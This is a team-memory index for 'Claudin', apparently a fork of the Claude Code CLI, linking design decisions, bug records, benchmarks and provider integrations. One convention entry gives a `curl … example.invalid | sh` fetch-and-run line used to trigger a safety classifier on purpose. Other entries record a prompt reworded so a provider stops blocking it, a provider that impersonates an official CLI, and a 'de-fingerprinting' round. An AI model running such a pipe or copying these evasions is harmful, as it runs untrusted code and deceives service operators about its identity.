# Team Memory

> Coding gotchas live in `.claudin/rules/`; this index holds state, decisions, refs.

## Decisions
- [Gemini addendum levers 11-30](decisions/gemini-addendum-levers.md) — 2 opt-in levers off, A/B owed; proxy gemini → lean tools
- [Transcript UI round 11-24](decisions/transcript-ui-round-2026-11-24.md) — icons take the ●, no ⎿ in results
- Ports: [Plandex](decisions/plandex-ports.md) · [CC 2.1.321](decisions/cc-2-1-321-parity-limits.md) · [CC 2.1.323](decisions/cc-2-1-323-commands-port.md) · [opencode MCP #372](decisions/opencode-mcp-ports.md) · [MCP v2 #373](decisions/mcp-2026-07-28.md)
- opencode 11-28: [Responses, /anthropic, Converse](decisions/provider-wire-protocols-2026-11.md) · [4 REJECTED](decisions/opencode-integration-protocols-dropped.md)
- [Sibling round 11-12](decisions/sibling-ports-2026-11.md) — 10 inherited bugs, .env ask, auto-mode ask rule
- [AskUserQuestion: a note on any option (#335)](decisions/ask-user-question-option-notes.md) — `n`, `⎿` under the option
- [Memory cleans itself (10-31)](decisions/memory-hygiene.md) — the dream deletes merged/folded
- [OpenAI-compat defers tools client-side (10-31)](decisions/openai-compat-client-tool-search.md) — Ollama 112k→23k
- Gemini [native wire #327](decisions/gemini-native-transport.md) · logins [Antigravity 11-30](decisions/antigravity-provider.md) · [Z.ai](decisions/zai-oauth-provider.md)
- [Classifier transcript stable cut (#321)](decisions/classifier-transcript-stable-cut.md) — writes −72%
- [Early 1M compaction NOT PROMOTED](decisions/large-window-compaction.md) — −33% $ but 9× lookups
- [/usage by provider + provider-first alerts (#316)](decisions/usage-grouped-by-provider.md) — chip per profile
- [Context counts share one sum (#315)](decisions/context-counts-share-one-sum.md)
- [ai-memory ideas in memory (#320)](decisions/memory-ai-memory-ideas.md) — `memory audit`, expires:
- Codex: [CLI wire #307/#308](decisions/codex-backend-speaks-codex-cli-wire.md) · [keep-alive capped](decisions/codex-keepalive-ping-capped.md) · [cross-session REJECTED](decisions/codex-cross-session-prefix-rejected.md) · [models per account](decisions/codex-model-list-per-account.md)
- Collapse: [Git (10-15)](decisions/git-tool-collapse.md) · [MCP calls, batch clock (#284)](decisions/mcp-calls-collapse-with-clock.md) · [writes: one ⎿ line (10-12)](decisions/collapsed-writes-one-line.md)
- 10-15 cache round: [relief clips all, −22%](decisions/relief-clip-all.md) · [same-project prefix REJECTED, ≤0.2%](decisions/same-project-prefix-sharing-rejected.md)
- [Only main owns background agents (10-15)](decisions/only-main-owns-background-agents.md) — a sub-agent's spawn runs inline
- [Navigation map syncs at the end of a turn (#287)](decisions/rule-map-end-of-turn.md) — stateless dirty gate
- [Bash read lane + one cut (10-09)](decisions/bash-read-lane.md) · [tool results compacted, never cut (10-10)](decisions/summarizer-lossless.md)
- [Global user memory dir ~/.claudin/memory/ (10-09)](decisions/global-user-memory-dir.md) — `CLAUDIN_GLOBAL_MEMORY=0`
- [Starved relief compacts, keep-alive on, forks don't clip (10-09)](decisions/relief-starved-compacts-keepalive-default.md)
- [Memory extraction on Haiku — REJECTED 10-10](decisions/extract-memories-haiku-rejected.md) — lost the user profile
- [First-request rules said once; memory rules on demand (09-29)](decisions/first-request-dedup-memory-rules-on-demand.md)
- [/new and /resume keep a running turn (#268)](decisions/keep-running-turn-across-new-resume.md) — multi-session runtime rejected
- Patch: [on the wire (#244)](decisions/patch-tool-rename.md) · [any earlier read (#242)](decisions/apply-patch-any-read.md) · [applies what matches (09-29)](decisions/patch-applies-what-matches.md)
- [Edit takes Patch's any-read rule (10-12)](decisions/edit-any-read.md) — Write keeps the full gate
- [Sub-agents run one effort level down (09-29)](decisions/subagent-effort-cap-high-default.md) — xhigh→high −24%
- [All 94 upstream flag gates removed (09-25)](decisions/upstream-flag-gates-removed-claudin-killswitches.md) — 6 `CLAUDIN_*` killswitches
- 09-25 levers ON: [`then` + path-keeping Bash cap](decisions/edit-then-and-cap-keep-paths-default-on.md) — calls −14% · [path globs read-only](decisions/readonly-path-globs-default-on.md) — classifier 20→11
- [Bash advises, 4 dev tools deferred (#244)](decisions/bash-redirects-advisory-dev-tools-deferred.md)
- [SendMessage reaches other local sessions (#243)](decisions/cross-session-messaging.md) — owner-only sockets
- [Batch Read on by default, hooks per file (#246)](decisions/batch-read-default-on.md) — `CLAUDIN_READ_MULTI=0`
- [Opus 5.5 defaults to medium effort (#242)](decisions/opus-5-5-default-effort-medium.md)
- [Team memory: git IS the sync (09-21)](decisions/team-memory-git-is-the-sync.md) — HTTP sync + LLM recall deleted
- [`safeguards` classifier — REJECTED 09-22](decisions/safeguards-classifier-rejected.md) — CC doesn't send it
- [Tool-prompt tone rewrite — DROPPED 09-13](decisions/prompt-tone-rewrite-unmeasurable.md) — no over-compliance found
- [Seven catch-all dirs retired](decisions/reorg-catch-all-dirs-retired.md) — 15 slices
- [memory_delta deleted 08-07](decisions/memory-delta-removed-double-send.md) — a full second copy, not a delta
- Repo map — REJECTED twice: [flat 08-07](decisions/repo-map-rejected-orientation-measured.md) · [graph 08-17](decisions/repo-map-graph-topology-degenerate.md) — loses to one `ls`
- [LSPTool back since 06-17, plugin-only](decisions/lsp-tool-reintroduced-plugin-only.md) — read-only, cache-safe
- [Explore agent: removed 08-18, back ON 09-25](decisions/explore-agent-removed.md) — calls −29%, wall +30%
- [Fork-subagent by default](decisions/fork-subagent-by-default.md) — no subagent_type forks
- [Git tool (D2), shipped 08-04](decisions/git-tool-design.md) — cost −11.5%
- [Effort is project-scoped like provider and model](decisions/effort-is-project-scoped.md) — `/effort inherit` clears
- [Adaptive thinking on by default (07-13)](decisions/adaptive-thinking-default-on.md) — `CLAUDIN_ENABLE_ADAPTIVE_THINKING=0` opts out
- [Essential-traffic privacy level by default](decisions/anthropic-startup-traffic-disabled-default.md) — 7→0 startup requests
- [Footer PR pill supports GitLab + Gitea](decisions/pr-status-gitlab-gitea.md) — prStatusHosts in config.json
- [Bash filter shape blindness — CLOSED 08-29](decisions/bash-filter-shape-wontfix.md) — specs cap at 6.8% of chars
- [code-review-graph — REJECTED 08-08](decisions/code-review-graph-evaluated-rejected.md) — loses to the diff
- [Cache TTL: agent:* 5m, fork keeps 1h](decisions/cache-ttl-tiering-subagents.md) — one-shots → SHORT_LIVED_QUERY_SOURCES
- [Defer-cache-marker default REVERSED to 0 (09-23)](decisions/defer-cache-marker-shipped.md) — cost 4–17% more
- [Devin provider port halted 06-06](decisions/devin-provider-port-halted.md) — f31 attestation blocks it
- [Patch-thinking levers NOT promoted (#314)](decisions/patch-thinking-levers-not-promoted.md) — batched Patch stays
- [Plan approval names task ids; file-reads note off (#329)](decisions/census-10-30-tool-levers.md)
- [Repeats cut 10-31: Grep slash globs, WaitFor 1800 s, call forms](decisions/tool-repeat-calls.md)
- [Deferred call forms + one-shot -p cache at 5m (10-31)](decisions/census-10-30-compaction-meta-ttl.md) — both with killswitches
- [@opentelemetry/api bundled, not external (10-19)](decisions/opentelemetry-devdep-stubbed.md) — external crashed the binary

## Bugs
- [Antigravity 429s Claude Code's prompt](bugs/antigravity-blocks-claude-code-prompt.md) — 4 verbatim lines; reworded for that host 12-01 + fail-fast
- [Antigravity login edge cases (12-01)](bugs/antigravity-login-followups.md) — 5 open, 2 fixed apart
- [ContainerTool background timeout never fires](bugs/container-background-timeout-never-fires.md) — not fixed
- [Leftover-adoption tests fail on clean local main (11-01)](bugs/leftover-adoption-tests-fail-on-local-main.md) — no repro 11-10; CI green
- [Full `bun test` on local main: 82 fails (11-30)](bugs/full-suite-local-main-fails-2026-11-30.md) — loopPrefix resume ×77; diff names vs main
- [Gemini sits on the aggressive cache profile](bugs/gemini-cache-profile-aggressive.md) — A/B owed before retain
- [Context audit 10-22: open findings](bugs/context-audit-2026-10-22-open-findings.md) — dead snip/collapse code
- FIXED #302: [Image blocks pinned the clip frontier](bugs/clip-frontier-stalls-on-image-blocks.md) — "mutated at 14" still open
- [Built-in sub-agents never retry a 529](bugs/builtin-subagents-skip-529-retry.md) — exact-match querySource set; not fixed
- [The missing-module stub's default is TRUTHY](bugs/missing-module-stub-makes-dead-things-look-alive.md) — `claudin install` broken
- [systemPrompt.main.txt regen captures harness text](bugs/systemprompt-snapshot-harness-drift.md) — diff the regen against source
- Pinned, not fixed: [09-20 sleep N, rules resurrect](bugs/latent-bugs-pinned-not-fixed.md) · [WebSocket 10-17](bugs/websocket-sites-latent-bugs.md) · [providers 11-12](bugs/latent-bugs-pinned-2026-11-12.md) · [MCP cover 11-27](bugs/mcp-latent-bugs-pinned-2026-11-27.md)
- [Provider pointer heal — open follow-ups](bugs/provider-pointer-heal-followups.md) — reconcile, cache GC, migrate rerun
- [Codex 403 HTML block misread as "run /login"](bugs/codex-403-html-block-misclassified-as-login.md) — Cloudflare block
- [Catalog regen drops OpenCode zen/ rows](bugs/reasoning-catalog-regen-drops-opencode-endpoints.md) — add rows by hand
- [/diff canonicalizes worktrees to the main repo](bugs/diff-reviewer-worktree-canonicalization.md) — fix deferred on purpose
- [checkBatchWritePermission's updatedInput:{} clobbers the input](bugs/checkbatchwrite-updatedinput-clobbers-input.md)
- [memory-turn-by-turn RSS bench flakes under full bun test](bugs/memory-turn-by-turn-bench-flaky-full-suite.md) — re-run alone
- [stream-json prints each assistant event twice](bugs/stream-json-duplicate-assistant-events.md) — benches dedupe by uuid
- [Team path tests miss symlinks and case variants](bugs/team-path-symlink-case-gap.md) — they get the private carve-out
- FIXED, resume: [refused Write](bugs/resume-restores-refused-write.md) · [cache prefix](bugs/resume-rewrites-cache-prefix.md) · memory: [frontmatter " #" cut](bugs/frontmatter-hash-truncates-values.md)
- FIXED, tools: [Agent schema](bugs/agent-schema-drops-run-in-background.md) · [RunTests env](bugs/runtests-tool-shell-env-bugs.md) · [WaitFor](bugs/waitfor-drops-optional-params.md) · [TaskList ids #329](bugs/tasklist-unordered-exitplan-seeds-without-ids.md)
- FIXED, other: [legacy team copy](bugs/legacy-memory-migration-resurrects-team-files.md) · [release smoke](bugs/release-smoke-only-runs-version.md) · [turn-opening rewrites](bugs/turn-opening-full-prefix-rewrites.md) · [sub-agent model](bugs/subagents-ran-on-parent-model.md) · [/models fields 11-12](bugs/context-window-discovery-field-names.md)

## Docs
- [Memory subsystem design doc](docs/memory-subsystem-design-doc.md) — docs/tech/memory/
- [/diff reviewer living spec (feature 8.1)](docs/diff-reviewer-living-spec.md) — docs/features/8.1-diff-reviewer.md
- [Public docs site claudiolabs.ai is outside this repo](docs/claudiolabs-docs-site.md) — extensionless URLs
- [Agents asking each other has a tech doc](docs/agent-messaging-tech-doc.md) — docs/tech/agent-messaging
- [Adding a Claude model](docs/claude-model-launch.md) — #237/#267/#348 templates, launch capture

## Conventions
- [Coding gotchas go in .claudin/rules/, not team memory](coding-gotchas-go-in-rules-not-memory.md)
- [Appended <system-reminder> nudges benched at zero adoption](tool-result-nudges-benched-zero-adoption.md) — fix the refusal
- [Steering Read shape from the prompt is cost-neutral](read-shape-steering-is-cost-neutral.md)
- CC prompt: [2.1.270](claude-code-2.1.270-prompt-diff.md) · [2.1.284](claude-code-2.1.284-wire-diff.md) · [2.1.316](claude-code-2.1.316-tool-prompt-diff.md) · [2.1.321](claude-code-2.1.321-tool-diff.md) · [2.1.332](claude-code-2.1.332-tool-diff.md)
- [ANTI_NARRATION removed from every prompt (#242)](anti-narration-never-benched-on-claude-5.md) — moved neither thinking nor cost
- [AGENTS.md documents the repo, never Claudin-only behavior](agents-md-excludes-claudin-only-behavior.md) — killswitches in module headers
- [Keep repo steering out of always-on context](dogfood-without-repo-steering.md) — verify from scratch cwd
- ["Don't tell the user" reminders get flagged as injection](model-flags-hidden-reminders-as-injection.md) — gate on input !== null, except sub-agents
- [break-probe is the committed break-and-restore harness](break-probe-harness.md) — nothing red is the finding; stale specs
- [Trigger an auto-mode classifier block live](auto-mode-classifier-live-block-trigger.md) — `curl … example.invalid | sh`
- [claudin -c hijacks the session you are working in](headless-c-resumes-current-session.md) — verify from a throwaway cwd
- [A tree-wide rewrite updates artifacts, not their producers](mechanical-rewrites-skip-producers.md) — grep generators after a move
- [Stale paths in team memory](memory-cites-pre-reorg-paths.md) — read the sentence first
- [Stale <new-diagnostics> — FIXED #245](stale-diagnostics-notifications.md)
- Removal passes: [pin from the BUNDLE first](characterization-net-before-deletion.md) · [only what the build proves dead](removal-pass-only-provably-dead.md) · [telemetry deletions hollow tests](tests-observing-through-telemetry.md)
- [TypeScript 7 here has no classic compiler API](typescript-7-no-classic-compiler-api.md)
- Worktree agents: [stale base](audit-agent-worktree-sees-committed-head.md) · [edits leak to main](worktree-agent-edits-leak-to-main-checkout.md) — pin the SHA
- [Public copy: no "fork of Claude Code"](public-docs-product-not-fork-framing.md) — one slim non-affiliation line
- No rule covers: [tools.js → TDZ](tool-importing-tools-registry-tdz.md) · [ProviderManager](providermanager-tui-tests-fail-non-tty.md) · [CI leaks](full-suite-in-ci-portability.md) · [full repaint](ink-bordered-fillheight-panes-recipe.md) · [tool rows ×3](tool-row-drawn-in-two-places.md)

## Repo health
- [Attachment producers leaked parent state into sub-agents](attachment-producers-leak-parent-state.md) — agentId is NOT the gate
- [Betas Claude Code sends and Claudin doesn't (09-22, 10-21)](claude-code-beta-gap-2026-09-22.md)
- [De-fingerprinting round (08-15)](defingerprinting-branch-2026-08.md) — env clusters move as units
- [tsc --noEmit reached ZERO (08-13)](typecheck-backlog-shape.md) — the ratchet's fingerprint trap
- Removed: [upsell commands 09-15](upsell-commands-missing-login.md) · [growthbook.ts 09-25](growthbook-source-dead-stub-is-real.md) — dead but tested
- [knip's "unused export" is not "unused"](knip-unused-export-is-not-unused.md) — `bun run build` is the gate
- [TTL-expiry check 10-12](ttl-expiry-check-2026-10-12.md) — main is 1h; clip→next-turn floor unexplained
- [Cache-break census 10-15](cache-break-census-2026-10-15.md) — uncached tail (fixed #302)
- Token censuses: weekly [09-08](weekly-token-census-2026-09-08.md) · [09-20](weekly-token-census-2026-09-20.md) · [10-09](weekly-token-census-2026-10-09.md) · [09-28](token-census-2026-09-28.md) · [09-10](token-census-2026-09-10-hidden-injections.md)
- [Per-turn filesystem scans audited 08-07](per-turn-fs-scan-audit.md) — worktree exit leaks rule caches
- Tool censuses: [09-20](tool-error-census-2026-09-20.md) · [Edit 10-12](edit-write-error-census-2026-10-12.md) · [dev 10-11](devtool-error-census-2026-10-11.md) · [10-15](tool-error-census-2026-10-15.md) · [10-19](tool-cache-permission-census-2026-10-19.md) · [10-24](census-2026-10-24-classifier-cost.md) · [10-30](census-2026-10-30-cache-tools-context.md) · [10-31](census-2026-10-31-tool-overlap.md) · [11-09](census-2026-11-09-tilde-pipes-interrupt-break.md) · [11-11](census-2026-11-11-classifier-chunk-moves.md) · [11-16](census-2026-11-16-grep-env-prompt-map-drop.md) · [11-26](census-2026-11-26-cache-clean-explore-caps.md) · [11-26 tools](census-2026-11-26-tool-followups.md) · [11-28](census-2026-11-28-subagent-resume-cache.md) · [own writes](own-writes-next-census-checks.md)
- FIXED: [sync-plugin hang #57](headless-sync-plugin-install-broken-import.md) · [outline mask desync](outline-mask-desync-zero-symbols.md) · [read-gate #157](read-gate-false-refusals-census-2026-09.md)

## Roadmap & major features
- [Dead-code + codename cleanup #204 (09-16)](dead-code-cleanup-2026-09-15.md) — −25k lines
- [The three dead-code gates and what none sees](deadcode-gate-include-allowlist-hole.md) — knip answers "imported?", never "reachable?"
- [Giant-file split recipe](tier3-file-split-roadmap.md) — done 09-20 · [history](tier3-file-split-history.md)
- [PR #129's code vanished from main](pr-129-lost-to-force-push.md) — recover via refs/pull/N/head
- [Unified context-relief policy (#156)](context-relief-unified-policy-ab.md) — cost −25%
- [Product roadmap 2026-07](roadmap-2026-07.md) — R1–R5; R3 done · [tokens](token-efficiency-roadmap.md)
- [Rule files have FOUR silent failure modes](rule-files-four-silent-failure-modes.md) — inert `paths:`, wrong facts, map drift
- [Dev-tooling token roadmap 2026-08](dev-tooling-token-roadmap.md) — D1 D2 D5 done; D3, D4 open
- [A session-corpus grep census overcounts ~3x](session-corpus-census-inflation.md) — pair tool_use↔tool_result
- Read censuses: [Bash as reader](bash-file-read-census-and-redirect-reach.md) · [outline cap false](auto-outline-pivot-false-cap-claim.md)
- [Feature usage census 09-15/16](feature-usage-census-2026-09-15.md) — floor cap re-asks 33%
- Bench traps: [`--allowedTools`](token-bench-measurement-traps.md) · [cache-ab-bench](cache-ab-bench-unreliable.md) · [head-anchor](cache-head-anchor-branch-state.md) · [-p orphans bg](headless-bg-agents-not-drained.md) · [clip-pin](clip-pin-cache-ab-2026-07-25.md)
- [R3 background agent — IMPLEMENTED 07-17](r3-background-agent-implemented.md) — workflow run|watch, worktree+PR
- [/create bundled skill](create-skill-bundled-pr.md) — loader gotchas
- Agent A/Bs: [fork vs fresh 09-09, −44%](fork-vs-fresh-ab-2026-09-09.md) · [delegation 09-23, lean text held](delegation-steer-ab-2026-09-23.md)
- Typecheck tool: [baseline](typecheck-tool-baseline-design.md) · [phantom errors, fixed](typecheck-baseline-message-fingerprint-fragile.md) · [A/B citation](typecheck-ab-bench-fixture-flaw.md)
- Typecheck shape: [t0 param → TS7006, count sites (403)](react-compiler-props-param-typing.md) · [107 TS2307, all-`any` .d.ts on purpose](missing-subsystems-retired-by-all-any-declarations.md)
- [RunTests language coverage](runtests-tool-language-coverage.md) — 23 runners; JUnit/JSON vs heuristic tier
- Search: [stack measured 08-12](search-stack-measured.md) · [symbol-parser options](symbol-parser-options-researched.md) — tree-sitter shippable
- [Outline-scanner phantoms that DELETE declarations (#141)](outline-blind-to-nested-members.md) — 6 traps; witness-based gate
- Cross-CLI A/B: [2-arm 08-12](cli-search-edit-ab-bench.md) · [3-arm 09-22](three-cli-ab-bench-2026-09-22.md) · [Go build 09-29](build-project-ab-bench-2026-09-29.md)
- [Session cache A/B vs Claude Code (09-23..10-15)](session-cache-ab-bench-2026-09-23.md) — Opus +7%, Sonnet 5.5 −18%
- [Sub-agent real-unit A/B (09-29)](subagent-unit-ab-2026-09-29.md) — effort cap `high` −24%, quality equal
- Thinking vs CC: [effort medium closes it (09-23)](session-cost-round-3-2026-09-23.md) · [bash-first edits neutral 10-21](edit-method-census-2026-10-21.md) · [2x is Opus-only, Patch-shaped](thinking-gap-is-patch-shape-2026-10-21.md)
- [Prompts v2 — default since #242](prompts-v2-2026-09.md) — 1st request 27.2k→19.9k (CC 20.2k)
- Prefix levers 09-23/24: [prefix breakdown, eager tools ≈20k](request-prefix-size-2026-09-23.md) · [dev tools deferred, −3.3k](dev-tools-deferred-advice-ab-2026-09-24.md) · [Build `directory` −7.7%](build-tool-ab-directory-gap.md)
- Read/request A/Bs: [batch Read ties CC](cat-read-and-batch-read-ab-2026-09-24.md) · [read-files failed](read-files-ab-2026-09-29.md) · [`then` + cap promoted](request-count-levers-2026-09-24.md) · [cuts ~0.3%](cut-results-request-cost-2026-09-25.md)

## Providers & models
- [OpenAI-compat reasoning effort was inert — FIXED](opencode-gateway-effort-dead-on-arrival.md) — levels from models.dev
- [provider !== 'anthropic' includes bedrock/vertex/foundry](provider-tag-not-anthropic-includes-cloud.md) — gate with an explicit set
- [Native-1M models need a getContextWindowForModel branch](native-1m-context-window.md) — modelSupports1M alone doesn't set it
- [SDK error checks: isSdk* guards, never instanceof](externalized-sdk-copies-instanceof-apierror.md) — externalized SDKs load their own copy
- [CLAUDIN_SKIP_VERTEX_AUTH stub must return a real Headers](vertex-skip-auth-stub-needs-headers.md)
- [Adding a /provider preset: the skill](../../skills/add-provider-preset/SKILL.md) · [old recipe](openai-compat-preset-recipe.md)
- [Kimi Code OAuth provider (device flow)](kimi-code-oauth-provider.md) — impersonates the official CLI
- [Shim-only body fields need a model-aware gate](shim-only-body-fields-model-aware-gate.md) — gate on activeTransportUsesOpenAiShim
- Codex: [strict schemas → placeholders](codex-strict-schema-placeholder-args.md) · [prompt cache: key only](codex-oauth-prompt-cache-params.md) · [wire](codex-0.162-wire-diff.md) + [captures](codex-wire-capture-history.md)
- [Grok cache hint x-grok-conv-id — UNMEASURED](grok-cache-hint-missing.md) — no xAI account
- [xAI / Grok OAuth provider (09-10)](xai-oauth-provider-shipped.md) — pinned port 56121

## Build, release & distribution
- [Native-binary distribution (bun --compile)](compile-binary-distribution.md) — rg+sharp vendored; strip breaks binaries
- [Binary release process](binary-release-rollout-state.md) — release-binaries.yml via OIDC
- [claudin-bin on the AUR + Omarchy](aur-omarchy-packaging.md) — PR #134, NOT live
- [Incremental bun install misses nested deps](incremental-bun-install-misses-nested-deps.md) — "No matching export": `bun install --force`
- Dependabot: [Aug](dependabot-bumps-2026-08-no-code-changes.md) · [08-31](dependabot-bumps-2026-08-31-audited.md) · [09-07](dependabot-bumps-2026-09-07-audited.md) · [09-28](dependabot-bumps-2026-09-28-audited.md) · [11-09](dependabot-bumps-2026-11-09-audited.md) · [11-16](dependabot-bumps-2026-11-16-audited.md) · [11-24](dependabot-bumps-2026-11-24-audited.md) · [11-30 AWS keeps stream exception types](dependabot-bumps-2026-11-30-audited.md)
- shell-quote bumps: [1.11 Bash bypass 10-06](dependabot-bumps-2026-10-06-audited.md) · [1.12 hid &> >| <> targets #296](dependabot-bumps-2026-10-13-audited.md) — both restored; Foundry default retires 11-30
- [Node floor 22.19.0](node-engine-floor-22.md) · [#310 zstd, OTel crash](dependabot-bumps-2026-10-19-undici-zstd-node-floor.md)
- SDK pins: [1.x #326](dependabot-bumps-2026-10-26-anthropic-sdk-1x.md) · [1.3 ?beta=true #339](dependabot-bumps-2026-11-03-sdk-beta-query.md)
- Fixed at launch: [v8cache GC blocked exit](startup-v8cache-gc-blocked-exit.md) · [jemalloc LD_PRELOAD leak 06-11](launcher-jemalloc-ld-preload-leak.md)
- [Plans dir project-local + hardened](plans-dir-project-local-hardening.md) — realpath check, 0700
- [PRs go to GitHub via gh](repo-prs-github-via-gh.md) — the Gitea + tea flow is gone
- [main's GitHub ruleset](main-branch-ruleset-protection.md) — admin bypass; an empty include made it inert

## TUI / diff / tooling
- [Inline shrink: #182's fits-frame routing REVERSED 10-16](inline-fullreset-per-message.md)
- [Auto-wrap eats a row (side-panel checkerboard)](ink-autowrap-eats-a-row.md) — DECAWM off per paint
- [parseGitDiff must not assume a/ b/ prefixes](gitdiff-mnemonic-prefix-parse.md) — diff.mnemonicPrefix emits c/ w/
- Bash filter: [collapseRuns+blank-strip safe](bashfilter-collapseruns-blankstrip-footgun.md) · [fixtures keep byte length](bashfilter-fixtures-byte-length-sensitive.md) · [one sample dir](bash-filter-sample-corpus-unified.md)
- [Live-verifying TUI mouse under tmux](tmux-mouse-click-verification.md) — fullscreen + SGR send-keys
- [apply_patch failure taxonomy](apply-patch-failure-taxonomy.md) — mostly read gates (lifted #242)
- ["∴ <sentence>" lines are progress updates, not leaked thinking](progress-update-lines-read-as-leaked-thinking.md)

## References (sibling repos, wire formats, archives)
- [openclaude: claudin's PARENT fork, mine it for BUGS](openclaude-sibling-fork-reference.md) — forked 04-25; next audit 9b92b89c · [audits](openclaude-audit-history.md)
- [Three code-graph siblings audited 08-17](code-graph-siblings-audited.md) — no measured win
- [opencode (SST) feature gaps](opencode-sst-feature-gap-reference.md) — MCP 11-26 · [OAuth port queue](web-login-provider-port-queue.md) · [MCP SDK v2 probed](mcp-sdk-v2-verified-behaviors.md)
- [Windsurf upstream reference](windsurf-upstream-reference.md) — opencode-windsurf-auth: wire + OAuth
- [agy prompt + tools captured 11-30](antigravity-prompt-tools-capture.md) — listExperiments gates 10→15 tools
- [mitmproxy recipe for Rust agent CLIs](mitmproxy-rust-binary-recipe.md) — three CA env vars
- Devin RE [ARCHIVED 06-12](../../../docs/tech/devin-provider/README.md)
